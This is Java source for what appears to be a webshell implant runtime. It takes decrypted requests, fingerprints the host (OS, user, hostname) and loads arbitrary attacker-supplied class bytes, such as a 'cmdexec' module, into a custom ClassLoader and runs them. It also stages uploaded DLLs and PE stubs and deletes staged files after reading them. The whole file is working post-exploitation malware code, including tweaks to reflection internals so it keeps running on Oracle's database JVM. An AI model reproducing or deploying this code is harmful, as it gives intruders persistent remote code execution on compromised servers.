package zq7kx;

import java.lang.reflect.Method;
import java.net.InetAddress;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

/**
 * ws-next native runtime (protocol WSNP v1).
 *
 * Transport-agnostic: the generated server template passes the decrypted request bytes
 * to {@link #dispatch(byte[])} and echoes back the returned JSON bytes.
 *
 * Protocol (UTF-8 JSON):
 *   request : {"v":1,"id":<any>,"op":"ping"|"call", ...}
 *   ping    : {"op":"ping"} -> data: {runtime, version, os, arch, user, hostname, javaVersion, modules}
 *   call    : {"op":"call","module":"cmdexec","method":"exec","args":{...}}
 *             -> data: module return value
 *
 * Only the tiny dispatcher lives in the payload; each `call` carries the module class
 * bytes (hex; gzip-compressed bytes are auto-detected) which are defined once per module
 * in the runtime ClassLoader, like a classic dynamic payload.
 *
 * Modules are ordinary Java classes with a public method taking a Map and returning a
 * JSON-serialisable object (Map / List / String / Number / Boolean / byte[]).
 */
public class WsRuntime {

    static {
        disableReflectionInflation();
    }

    /**
     * Oracle OJVM (JServer VM) throws "LinkageError: loader constraints violated" after
     * reflection inflates a Method/Constructor to a generated accessor (~15 calls) for
     * classes defined by our custom ClassLoader. Raising the inflation threshold keeps
     * using the native accessor and avoids generated accessor classes entirely.
     */
    private static boolean isOracleJvm() {
        String vm = System.getProperty("java.vm.name", "").toLowerCase();
        String os = System.getProperty("os.name", "").toLowerCase();
        return vm.indexOf("jserver") >= 0 || os.indexOf("unknown") >= 0;
    }

    private static void disableReflectionInflation() {
        try {
            if (!isOracleJvm()) {
                return;
            }
            System.setProperty("sun.reflect.inflationThreshold", "2147483647");
            Class<?> rf = Class.forName("sun.reflect.ReflectionFactory");
            java.lang.reflect.Field f = rf.getDeclaredField("inflationThreshold");
            f.setAccessible(true);
            f.setInt(null, Integer.MAX_VALUE);
        } catch (Throwable ignore) {
        }
    }

    /**
     * Oracle OJVM inflates a Method to a generated accessor after ~15 invokes and then
     * fails with "LinkageError: loader constraints violated" while defining the accessor
     * class for module classes loaded by our custom ClassLoader. Keep the native
     * accessor by resetting NativeMethodAccessorImpl.numInvocations before each invoke.
     */
    private static void keepNativeAccessor(Method m) {
        if (!isOracleJvm()) {
            return;
        }
        try {
            java.lang.reflect.Field rootF = Method.class.getDeclaredField("root");
            rootF.setAccessible(true);
            Object root = rootF.get(m);
            if (root == null) {
                root = m;
            }
            java.lang.reflect.Field accF = Method.class.getDeclaredField("methodAccessor");
            accF.setAccessible(true);
            Object acc = accF.get(root);
            if (acc == null) {
                return;
            }
            java.lang.reflect.Field delF = acc.getClass().getDeclaredField("delegate");
            delF.setAccessible(true);
            Object del = delF.get(acc);
            if (del == null) {
                return;
            }
            if (del.getClass().getName().equals("sun.reflect.NativeMethodAccessorImpl")) {
                java.lang.reflect.Field nf = del.getClass().getDeclaredField("numInvocations");
                nf.setAccessible(true);
                nf.setInt(del, 0);
            }
        } catch (Throwable ignore) {
        }
    }

    public static final int PROTOCOL_VERSION = 1;

    private static final Map<String, Class<?>> MODULES = new LinkedHashMap<String, Class<?>>();
    private static final Map<String, Object> MODULE_INSTANCES = new LinkedHashMap<String, Object>();
    private static final Map<String, byte[]> ASSETS = new LinkedHashMap<String, byte[]>();
    private static final Map<String, java.io.ByteArrayOutputStream> ASSET_PARTS =
            new LinkedHashMap<String, java.io.ByteArrayOutputStream>();
    private static final WsClassLoader LOADER = new WsClassLoader();

    private static Class<?> TOKEN_OWNER = null;

    public static final class WsClassLoader extends ClassLoader {
        public WsClassLoader() {
            super(WsRuntime.class.getClassLoader());
        }

        public Class<?> define(String name, byte[] bytes) {
            java.security.ProtectionDomain domain = WsRuntime.class.getProtectionDomain();
            if (name == null || name.length() == 0) {
                return defineClass(null, bytes, 0, bytes.length, domain);
            }
            return defineClass(name, bytes, 0, bytes.length, domain);
        }
    }


    /** Entry point: request JSON bytes -> response JSON bytes. */
    public static byte[] dispatch(byte[] request) {
        Object id = null;
        if (request == null || request.length == 0) {
            return error(null, "BAD_REQUEST", "empty request", null);
        }
        try {
            Map<String, Object> req = Json.parseObject(new String(request, "UTF-8"));
            id = req.get("id");
            String op = str(req.get("op"));
            if ("ping".equals(op)) {
                return ok(id, ping());
            }
            if ("call".equals(op)) {
                return call(id, req);
            }
            if ("asset".equals(op)) {
                return assetPut(id, req);
            }
            return error(id, "BAD_OP", "unknown op: " + op, null);
        } catch (IllegalArgumentException bad) {
            return error(id, "BAD_REQUEST", describe(bad), null);
        } catch (Throwable t) {
            return error(id, "INTERNAL", describe(t), null);
        }
    }

    /**
     * Shared binary assets uploaded once per runtime (native helper DLL, PE stubs, .NET host)
     * and staged memfiles. Returns null when the asset has not been uploaded yet.
     */
    public static byte[] asset(String name) {
        if (name == null) {
            return null;
        }
        synchronized (ASSETS) {
            return ASSETS.get(name);
        }
    }

    /** Consume a staged memfile asset (removed from the registry to free memory). */
    public static byte[] takeAsset(String name) {
        if (name == null) {
            return null;
        }
        synchronized (ASSETS) {
            return ASSETS.remove(name);
        }
    }

    private static byte[] gunzip(byte[] packed) throws Exception {
        java.util.zip.GZIPInputStream gis = new java.util.zip.GZIPInputStream(
                new java.io.ByteArrayInputStream(packed));
        java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = gis.read(buf)) != -1) {
            if (n > 0) {
                bos.write(buf, 0, n);
            }
        }
        gis.close();
        return bos.toByteArray();
    }

    private static long longVal(Object v, long fallback) {
        if (v == null) {
            return fallback;
        }
        try {
            return Long.parseLong(String.valueOf(v).trim());
        } catch (Throwable ignore) {
            return fallback;
        }
    }

    private static boolean boolVal(Object v, boolean fallback) {
        if (v == null) {
            return fallback;
        }
        String t = String.valueOf(v).trim().toLowerCase();
        if (t.equals("true") || t.equals("1") || t.equals("yes")) {
            return true;
        }
        if (t.equals("false") || t.equals("0") || t.equals("no")) {
            return false;
        }
        return fallback;
    }

    /**
     * op "asset": register a shared asset or a staged memfile.
     *   single-shot : { name, data(base64), gz } -> stored directly
     *   chunked     : { name, chunk:true, data(base64), offset?, gz, last } -> appended in order,
     *                 decompressed and stored on the last chunk.
     */
    private static byte[] assetPut(Object id, Map<String, Object> req) {
        String name = str(req.get("name"));
        if (name == null || name.trim().length() == 0) {
            return error(id, "BAD_REQUEST", "asset name required", null);
        }
        name = name.trim();
        String data = str(req.get("data"));
        if (data == null) {
            data = "";
        }
        boolean gz = boolVal(req.get("gz"), false);
        boolean chunked = boolVal(req.get("chunk"), false);
        boolean last = boolVal(req.get("last"), !chunked);
        try {
            byte[] part = Wb64.decode(data.replaceAll("\\s+", ""));
            if (!chunked) {
                byte[] plain = gz ? gunzip(part) : part;
                synchronized (ASSETS) {
                    ASSETS.put(name, plain);
                }
                Map<String, Object> out = new LinkedHashMap<String, Object>();
                out.put("name", name);
                out.put("size", Integer.valueOf(plain.length));
                out.put("complete", Boolean.TRUE);
                return ok(id, out);
            }
            String from_path = str(req.get("fromPath"));
            if (from_path != null && from_path.trim().length() > 0) {
                // Register an already-staged target file as a memfile asset. Relative names
                // are looked up in the target temp dir first and then the JVM working dir
                // (where fileman write resolves relative paths); the file is removed after read.
                String fpName = from_path.trim();
                java.io.File pf = new java.io.File(fpName);
                if (!pf.isAbsolute()) {
                    java.io.File inTmp = new java.io.File(
                            System.getProperty("java.io.tmpdir", "."), fpName);
                    if (inTmp.isFile()) {
                        pf = inTmp;
                    }
                }
                if (!pf.isFile()) {
                    return error(id, "ASSET_ERROR", "file not found: " + fpName, null);
                }
                java.io.FileInputStream fin = new java.io.FileInputStream(pf);
                java.io.ByteArrayOutputStream fbos = new java.io.ByteArrayOutputStream();
                try {
                    byte[] fbuf = new byte[8192];
                    int fn;
                    while ((fn = fin.read(fbuf)) != -1) {
                        if (fn > 0) {
                            fbos.write(fbuf, 0, fn);
                        }
                    }
                } finally {
                    fin.close();
                }
                byte[] plain = fbos.toByteArray();
                try {
                    pf.delete();
                } catch (Throwable ignore) {
                }
                synchronized (ASSETS) {
                    ASSETS.put(name, plain);
                }
                Map<String, Object> out = new LinkedHashMap<String, Object>();
                out.put("name", name);
                out.put("size", Integer.valueOf(plain.length));
                out.put("complete", Boolean.TRUE);
                return ok(id, out);
            }
            long offset = longVal(req.get("offset"), -1L);
            synchronized (ASSETS) {
                java.io.ByteArrayOutputStream bos = ASSET_PARTS.get(name);
                if (bos == null) {
                    bos = new java.io.ByteArrayOutputStream();
                }
                if (offset >= 0L && offset != (long) bos.size()) {
                    Map<String, Object> extra = new LinkedHashMap<String, Object>();
                    extra.put("expected", Integer.valueOf(bos.size()));
                    extra.put("got", Long.valueOf(offset));
                    return error(id, "ASSET_OFFSET", "asset chunk offset mismatch for " + name, extra);
                }
                if (part.length > 0) {
                    bos.write(part, 0, part.length);
                }
                Map<String, Object> out = new LinkedHashMap<String, Object>();
                out.put("name", name);
                out.put("received", Integer.valueOf(bos.size()));
                if (!last) {
                    ASSET_PARTS.put(name, bos);
                    out.put("complete", Boolean.FALSE);
                    return ok(id, out);
                }
                ASSET_PARTS.remove(name);
                byte[] all = bos.toByteArray();
                byte[] plain = gz ? gunzip(all) : all;
                ASSETS.put(name, plain);
                out.put("size", Integer.valueOf(plain.length));
                out.put("complete", Boolean.TRUE);
                return ok(id, out);
            }
        } catch (Throwable t) {
            return error(id, "ASSET_ERROR", describe(t), null);
        }
    }

    private static Map<String, Object> ping() {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("os", System.getProperty("os.name", "") + " " + System.getProperty("os.version", ""));
        out.put("arch", System.getProperty("os.arch", ""));
        out.put("user", System.getProperty("user.name", ""));
        String host = "";
        try {
            host = InetAddress.getLocalHost().getHostName();
        } catch (Throwable ignore) {
        }
        out.put("hostname", host);
        return out;
    }

    private static byte[] call(Object id, Map<String, Object> req) throws Exception {
        String module = str(req.get("module"));
        String method = str(req.get("method"));
        if (method == null) {
            method = "handle";
        }
        Map<String, Object> args;
        Object rawArgs = req.get("args");
        if (rawArgs instanceof Map) {
            args = castMap(rawArgs);
        } else {
            args = new LinkedHashMap<String, Object>();
        }
        if (module == null || module.length() == 0) {
            Map<String, Object> extra = new LinkedHashMap<String, Object>();
            extra.put("module", module);
            return error(id, "MODULE_NOT_FOUND", "unknown module: " + module, extra);
        }
        Class<?> cls;
        synchronized (MODULES) {
            cls = MODULES.get(module);
            if (cls == null) {
                String data = str(req.get("data"));
                if (data == null || data.length() == 0) {
                    Map<String, Object> extra = new LinkedHashMap<String, Object>();
                    extra.put("module", module);
                    return error(id, "MODULE_NOT_FOUND", "module data required: " + module, extra);
                }
                byte[] classBytes = hexBytes(data);
                if (classBytes.length >= 2 && (classBytes[0] & 0xff) == 0x1f && (classBytes[1] & 0xff) == 0x8b) {
                    classBytes = gunzip(classBytes);
                }
                cls = LOADER.define(null, classBytes);
                try {
                    cls.getMethod("enter");
                    cls.getMethod("leave");
                    TOKEN_OWNER = cls;
                } catch (Throwable ignore) {
                }
                // Create the module singleton once: Oracle OJVM fails with a
                // LinkageError if a reflected constructor is inflated (~15 calls).
                Object inst = cls.getConstructor().newInstance();
                MODULES.put(module, cls);
                MODULE_INSTANCES.put(module, inst);
            }
        }
        Object instance;
        synchronized (MODULES) {
            instance = MODULE_INSTANCES.get(module);
        }
        if (instance == null) {
            Object inst = cls.getConstructor().newInstance();
            synchronized (MODULES) {
                MODULE_INSTANCES.put(module, inst);
                instance = inst;
            }
        }
        Class<?> tokenOwner = TOKEN_OWNER;
        boolean tokenEntered = false;
        if (tokenOwner != null && tokenOwner != cls) {
            if (tokenOwner != null) {
                try {
                    Object r = tokenOwner.getMethod("enter").invoke(null);
                    tokenEntered = Boolean.TRUE.equals(r);
                } catch (Throwable ignore) {
                    tokenEntered = false;
                }
            }
        }
        Object result;
        try {
            try {
                Method m = cls.getMethod(method, Map.class);
                keepNativeAccessor(m);
                result = m.invoke(instance, args);
            } catch (NoSuchMethodException nsme) {
                result = invokeFlexible(instance, cls, method, args);
            }
        } finally {
            if (tokenEntered && tokenOwner != null) {
                try {
                    tokenOwner.getMethod("leave").invoke(null);
                } catch (Throwable ignore) {
                }
            }
        }
        return ok(id, result);
    }

    /** Fallback reflection: zero-arg methods, Map-compatible single arg, or positional "0","1",... args. */
    private static Object invokeFlexible(Object instance, Class<?> cls, String method, Map<String, Object> args) throws Exception {
        Method[] methods = cls.getMethods();
        for (int i = 0; i < methods.length; i++) {
            Method m = methods[i];
            if (!m.getName().equalsIgnoreCase(method)) {
                continue;
            }
            Class<?>[] pt = m.getParameterTypes();
            if (pt.length == 0) {
                return m.invoke(instance);
            }
            if (pt.length == 1 && pt[0].isAssignableFrom(Map.class)) {
                return m.invoke(instance, args);
            }
        }
        for (int i = 0; i < methods.length; i++) {
            Method m = methods[i];
            if (!m.getName().equalsIgnoreCase(method)) {
                continue;
            }
            Class<?>[] pt = m.getParameterTypes();
            if (pt.length == 0) {
                return m.invoke(instance);
            }
            if (args.containsKey("0") || args.size() == pt.length) {
                Object[] values = new Object[pt.length];
                for (int j = 0; j < pt.length; j++) {
                    Object raw = args.containsKey(String.valueOf(j)) ? args.get(String.valueOf(j)) : null;
                    values[j] = convertArg(pt[j], raw);
                }
                return m.invoke(instance, values);
            }
        }
        throw new NoSuchMethodException(cls.getName() + "." + method + "(Map)");
    }

    private static byte[] hexBytes(String hex) {
        int n = hex.length() / 2;
        byte[] out = new byte[n];
        for (int i = 0; i < n; i++) {
            out[i] = (byte) Integer.parseInt(hex.substring(i * 2, i * 2 + 2), 16);
        }
        return out;
    }

    private static Object convertArg(Class<?> target, Object value) {
        if (value == null) {
            return null;
        }
        if (target.isInstance(value)) {
            return value;
        }
        String text = String.valueOf(value);
        if (target == String.class) {
            return text;
        }
        if (target == byte[].class) {
            try {
                return Wb64.decode(text);
            } catch (Throwable ignore) {
                return text.getBytes();
            }
        }
        if (target == int.class || target == Integer.class) {
            return Integer.valueOf(text);
        }
        if (target == long.class || target == Long.class) {
            return Long.valueOf(text);
        }
        if (target == boolean.class || target == Boolean.class) {
            return Boolean.valueOf(text);
        }
        return value;
    }

    private static byte[] ok(Object id, Object data) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("v", Integer.valueOf(PROTOCOL_VERSION));
        out.put("id", id);
        out.put("ok", Boolean.TRUE);
        out.put("data", data);
        return toJsonBytes(out);
    }

    private static byte[] error(Object id, String code, String msg, Map<String, Object> extra) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("v", Integer.valueOf(PROTOCOL_VERSION));
        out.put("id", id);
        out.put("ok", Boolean.FALSE);
        out.put("code", code);
        out.put("err", msg);
        if (extra != null) {
            out.putAll(extra);
        }
        return toJsonBytes(out);
    }

    private static byte[] toJsonBytes(Object value) {
        try {
            return Json.stringify(value).getBytes("UTF-8");
        } catch (Throwable t) {
            return ("{\"v\":1,\"ok\":false,\"code\":\"ENCODE\",\"err\":\"" + describe(t) + "\"}")
                    .getBytes();
        }
    }

    @SuppressWarnings("unchecked")
    private static Map<String, Object> castMap(Object o) {
        return (Map<String, Object>) o;
    }

    private static String str(Object o) {
        return o == null ? null : String.valueOf(o);
    }

    public static String describe(Throwable t) {
        Throwable cur = t;
        while (cur.getCause() != null && cur.getCause() != cur) {
            cur = cur.getCause();
        }
        return cur.getClass().getSimpleName() + ": " + cur.getMessage();
    }

    /**
     * Standalone entry for local testing: reads one JSON request per line from stdin,
     * writes one JSON response per line to stdout (keeps loaded modules in-process).
     */
    public static void main(String[] args) throws Exception {
        java.io.BufferedReader br = new java.io.BufferedReader(
                new java.io.InputStreamReader(System.in, "UTF-8"));
        String line;
        while ((line = br.readLine()) != null) {
            if (line.trim().length() == 0) {
                continue;
            }
            byte[] resp = dispatch(line.getBytes("UTF-8"));
            System.out.println(new String(resp, "UTF-8"));
            System.out.flush();
        }
    }

    // ------------------------------------------------------------------
    // Minimal JSON reader / writer (no external dependencies)
    // ------------------------------------------------------------------

    public static final class Json {
        private final String s;
        private int i;

        private Json(String s) {
            this.s = s;
        }

        public static Map<String, Object> parseObject(String text) {
            Json p = new Json(text);
            p.ws();
            Object v = p.value();
            if (!(v instanceof Map)) {
                throw new IllegalArgumentException("JSON object expected");
            }
            return castMap(v);
        }

        public static Object parse(String text) {
            Json p = new Json(text);
            p.ws();
            return p.value();
        }

        private void ws() {
            while (i < s.length() && Character.isWhitespace(s.charAt(i))) {
                i++;
            }
        }

        private Object value() {
            ws();
            if (i >= s.length()) {
                throw new IllegalArgumentException("unexpected end of JSON");
            }
            char c = s.charAt(i);
            if (c == '{') {
                return object();
            }
            if (c == '[') {
                return array();
            }
            if (c == '"') {
                return string();
            }
            if (s.startsWith("true", i)) {
                i += 4;
                return Boolean.TRUE;
            }
            if (s.startsWith("false", i)) {
                i += 5;
                return Boolean.FALSE;
            }
            if (s.startsWith("null", i)) {
                i += 4;
                return null;
            }
            return number();
        }

        private Map<String, Object> object() {
            Map<String, Object> m = new LinkedHashMap<String, Object>();
            i++; // {
            ws();
            if (i < s.length() && s.charAt(i) == '}') {
                i++;
                return m;
            }
            while (true) {
                ws();
                String k = string();
                ws();
                if (s.charAt(i) != ':') {
                    throw new IllegalArgumentException("JSON missing ':'");
                }
                i++;
                m.put(k, value());
                ws();
                char c = s.charAt(i++);
                if (c == '}') {
                    return m;
                }
                if (c != ',') {
                    throw new IllegalArgumentException("JSON missing ','");
                }
            }
        }

        private List<Object> array() {
            List<Object> l = new ArrayList<Object>();
            i++; // [
            ws();
            if (i < s.length() && s.charAt(i) == ']') {
                i++;
                return l;
            }
            while (true) {
                l.add(value());
                ws();
                char c = s.charAt(i++);
                if (c == ']') {
                    return l;
                }
                if (c != ',') {
                    throw new IllegalArgumentException("JSON missing ','");
                }
            }
        }

        private String string() {
            if (s.charAt(i) != '"') {
                throw new IllegalArgumentException("JSON string expected");
            }
            i++;
            StringBuilder sb = new StringBuilder();
            while (i < s.length()) {
                char c = s.charAt(i++);
                if (c == '"') {
                    return sb.toString();
                }
                if (c != '\\') {
                    sb.append(c);
                    continue;
                }
                char e = s.charAt(i++);
                switch (e) {
                    case '"': sb.append('"'); break;
                    case '\\': sb.append('\\'); break;
                    case '/': sb.append('/'); break;
                    case 'b': sb.append('\b'); break;
                    case 'f': sb.append('\f'); break;
                    case 'n': sb.append('\n'); break;
                    case 'r': sb.append('\r'); break;
                    case 't': sb.append('\t'); break;
                    case 'u':
                        sb.append((char) Integer.parseInt(s.substring(i, i + 4), 16));
                        i += 4;
                        break;
                    default:
                        throw new IllegalArgumentException("JSON bad escape \\" + e);
                }
            }
            throw new IllegalArgumentException("JSON unterminated string");
        }

        private Object number() {
            int start = i;
            while (i < s.length()) {
                char c = s.charAt(i);
                if ((c >= '0' && c <= '9') || c == '-' || c == '+' || c == '.' || c == 'e' || c == 'E') {
                    i++;
                } else {
                    break;
                }
            }
            String t = s.substring(start, i);
            if (t.indexOf('.') >= 0 || t.indexOf('e') >= 0 || t.indexOf('E') >= 0) {
                return Double.valueOf(t);
            }
            return Long.valueOf(t);
        }

        public static String stringify(Object v) {
            StringBuilder sb = new StringBuilder();
            write(sb, v);
            return sb.toString();
        }

        private static void write(StringBuilder sb, Object v) {
            if (v == null) {
                sb.append("null");
            } else if (v instanceof String) {
                escape(sb, (String) v);
            } else if (v instanceof Boolean || v instanceof Number) {
                sb.append(v.toString());
            } else if (v instanceof byte[]) {
                sb.append('"');
                sb.append(Wb64.encodeToString((byte[]) v));
                sb.append('"');
            } else if (v instanceof Map) {
                sb.append('{');
                boolean first = true;
                for (Map.Entry<?, ?> e : ((Map<?, ?>) v).entrySet()) {
                    if (!first) {
                        sb.append(',');
                    }
                    first = false;
                    escape(sb, String.valueOf(e.getKey()));
                    sb.append(':');
                    write(sb, e.getValue());
                }
                sb.append('}');
            } else if (v.getClass().isArray()) {
                sb.append('[');
                int len = java.lang.reflect.Array.getLength(v);
                for (int i = 0; i < len; i++) {
                    if (i > 0) {
                        sb.append(',');
                    }
                    Object item = java.lang.reflect.Array.get(v, i);
                    if (item instanceof Character) {
                        escape(sb, String.valueOf(item));
                    } else {
                        write(sb, item);
                    }
                }
                sb.append(']');
            } else if (v instanceof Iterable) {
                sb.append('[');
                boolean first = true;
                for (Object item : (Iterable<?>) v) {
                    if (!first) {
                        sb.append(',');
                    }
                    first = false;
                    write(sb, item);
                }
                sb.append(']');
            } else {
                escape(sb, String.valueOf(v));
            }
        }

        private static void escape(StringBuilder sb, String s) {
            sb.append('"');
            for (int k = 0; k < s.length(); k++) {
                char c = s.charAt(k);
                switch (c) {
                    case '"': sb.append("\\\""); break;
                    case '\\': sb.append("\\\\"); break;
                    case '\n': sb.append("\\n"); break;
                    case '\r': sb.append("\\r"); break;
                    case '\t': sb.append("\\t"); break;
                    default:
                        if (c < 0x20) {
                            sb.append(String.format("\\u%04x", Integer.valueOf(c)));
                        } else {
                            sb.append(c);
                        }
                }
            }
            sb.append('"');
        }
    }
}
